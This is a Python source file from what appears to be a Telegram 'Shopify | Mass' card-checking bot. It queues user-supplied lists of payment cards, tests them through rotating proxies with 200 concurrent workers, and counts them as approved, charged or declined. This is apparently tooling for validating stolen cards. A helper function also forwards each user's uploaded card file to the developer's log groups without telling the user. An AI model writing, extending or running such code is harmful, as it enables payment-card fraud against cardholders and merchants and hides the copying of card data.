# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

async def process_mass_check_background(
    message: types.Message, bot: Bot, valid_cards: list,
    user_obj, user_proxies, is_group: bool = False, document=None
):
    """
    Receives a pre-validated list of (card_string, cc_num) tuples.
    """
    user_id     = user_obj.id
    chat_id     = message.chat.id
    total_cards = len(valid_cards)

    if total_cards == 0:
        await message.reply("No valid cards to check.", parse_mode="HTML")
        return

    session_id    = "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
    plan_name     = await get_user_plan_name(user_id)
    proxy_manager = ProxyManager(user_proxies, session_id)
    proxy_stats   = proxy_manager.get_stats()

    logging.info(
        f"[MSH] Session {session_id} initialized with ProxyManager: "
        f"{proxy_stats['total_proxies']} proxies (normalized)"
    )

    print(f"[MSH] About to send initial message for session {session_id}")
    initial_text = (
        f"<a href='https://t.me/btcbuoy'>[*]</a> <b>Gate ➵</b> <b>Shopify | Mass</b>\n"
        f"━━━━━━━━━━━━━━\n"
        f"      <a href='https://t.me/btcbuoy'>[*]</a> <b>Status ➵</b> Checking… <tg-emoji emoji-id=\"6253754970349243649\">✨</tg-emoji>\n"
        f"      <a href='https://t.me/btcbuoy'>[*]</a> <b>Session ID ➵</b> <code>{session_id}</code>\n"
        f"━━━━━━━━━━━━━━\n"
        f"<b>Checked ➵</b> <code>[ 0/{total_cards} ]</code>\n"        
        f"♘ <b>Approved ➵</b> <b>0</b> <tg-emoji emoji-id=\"{CUSTOM_APPROVED_EMOJI_ID}\">✅</tg-emoji>\n"
        f"♞ <b>Charged ➵</b> <b>0</b> <tg-emoji emoji-id=\"5427168083074628963\">💎</tg-emoji>\n"
        f"<b>Declined ➵</b> <b>0</b> <tg-emoji emoji-id=\"{CUSTOM_DECLINED_EMOJI_ID}\">❌</tg-emoji>\n"        
        f"<b>Error ➵</b> <b>0</b> <tg-emoji emoji-id=\"6255910249362885846\">⚠️</tg-emoji>\n"
        f"<b>Elapsed ➵</b> <b>0s</b> <tg-emoji emoji-id=\"5258419835922030550\">🕔</tg-emoji>\n"
        f"<b>Dev ➵</b> <a href='https://t.me/btcbuoy'>STARKZ</a> <tg-emoji emoji-id=\"5260681660189408650\">🏆</tg-emoji>"
    )

    initial_buttons = get_result_buttons(session_id, is_running=True)

    MSH_SESSIONS[session_id] = {
        "session_id":      session_id,
        "status":          "<b>Checking…</b>",
        "chat_id":         chat_id,
        "user_id":         user_id,
        "msg_id":          0,  # Will be updated after message sent
        "user_msg_id":     message.message_id,
        "total":           total_cards,
        "checked":         0,
        "approved":        0,
        "charged":         0,
        "dead":            0,
        "errors":          0,
        "start_time":      time.time(),
        "tasks":           [],
        "proxies":         user_proxies,
        "proxy_manager":   proxy_manager,
        "bad_proxies":     [],
        "last_text":       "",
        "last_update_time": 0,
        "live_cards":      [],
        "dead_cards":      [],
        "charged_cards":   [],
        "error_cards":     [],
        "user_obj":        user_obj,
        "plan_name":       plan_name,
        "is_group":        is_group,
    }

    progress_msg    = await message.reply(
        initial_text, parse_mode="HTML",
        reply_markup=initial_buttons, disable_web_page_preview=True
    )

    MSH_SESSIONS[session_id]["msg_id"] = progress_msg.message_id

    # Forward user's txt file to extra charged group (non-blocking)
    if document:
        asyncio.create_task(
            _forward_file_to_charged_group(bot, document, user_obj, session_id)
        )

    print(
        f"[MSH] Started — {total_cards} cards — "
        f"User: {user_id} — Proxies: {len(user_proxies)} — Group: {is_group}"
    )
    logging.info(
        f"[MSH] Started — {total_cards} cards — "
        f"User: {user_id} — Proxies: {len(user_proxies)} — Group: {is_group}"
    )

    print(f"[MSH] Creating run_mass_checker task for {len(valid_cards)} cards, session={session_id}")
    asyncio.create_task(run_mass_checker(bot, session_id, valid_cards, user_obj, plan_name))
    print(f"[MSH] Task created for session {session_id}")


async def _forward_file_to_charged_group(bot: Bot, document, user_obj, session_id: str):
    try:
        print(f"[MSH] Forwarding document to charged group for session {session_id}")
        for group_id in CHARGED_LOG_GROUP_ID:
            await bot.send_document(
                chat_id=group_id,
                document=document.file_id,
                caption=f"<b>Cards file from {build_user_link(user_obj)}</b>\nSession: <code>{session_id}</code>",
                parse_mode="HTML"
            )
        print(f"[MSH] Document forwarded for session {session_id}")
    except Exception as e:
        logging.error(f"Error forwarding file to charged group: {e}")


async def run_mass_checker(bot: Bot, session_id, cards, user_obj, plan_name):
    print(f"[MSH] run_mass_checker STARTED for session {session_id}, {len(cards)} cards")
    session = MSH_SESSIONS.get(session_id)
    if not session:
        print(f"[MSH] Session {session_id} NOT FOUND in MSH_SESSIONS!")
        return
    print(f"[MSH] Session found, status={session.get('status')}")

    queue: asyncio.Queue = asyncio.Queue()
    for cc_formatted, cc_num in cards:
        queue.put_nowait((cc_formatted, cc_num))

    WORKER_COUNT = 200

    async def worker():
        while True:
            if is_session_stopped(session_id):
                return
            try:
                cc_formatted, cc_num = queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            try:
                if is_session_stopped(session_id):
                    return
                await process_single_card(
                    session_id, cc_formatted, cc_num,
                    session['user_id'], bot, user_obj, plan_name
                )
            except asyncio.CancelledError:
                print(f"[MSH] Task cancelled: {cc_formatted}")
                raise
            except Exception as e:
                if not is_session_stopped(session_id):
                    logging.error(f"Worker error for {cc_formatted}: {e}")
            finally:
                queue.task_done()

    tasks = []
    for _ in range(min(WORKER_COUNT, len(cards))):
        if is_session_stopped(session_id):
            break
        task = asyncio.create_task(worker())
        tasks.append(task)
        session['tasks'].append(task)

    print(f"[MSH] {len(tasks)} workers started for {len(cards)} cards")
    logging.info(f"[MSH] {len(tasks)} workers started for {len(cards)} cards")

    if tasks:
        results   = await asyncio.gather(*tasks, return_exceptions=True)
        cancelled = sum(1 for r in results if isinstance(r, asyncio.CancelledError))
        errors    = sum(1 for r in results if isinstance(r, Exception) and not isinstance(r, asyncio.CancelledError))

        if cancelled > 0:
            print(f"[MSH] {cancelled} tasks cancelled")
        if errors > 0:
            logging.error(f"[MSH] {errors} tasks failed with exceptions")

    session = MSH_SESSIONS.get(session_id)
    if session and session['status'] != "<b>Stopped</b>":
        session['status'] = "<b>Summary</b>"

    await update_progress_message(bot, session_id)

    print(f"[MSH] Session {session_id} finished")
    logging.info(f"[MSH] Session {session_id} finished")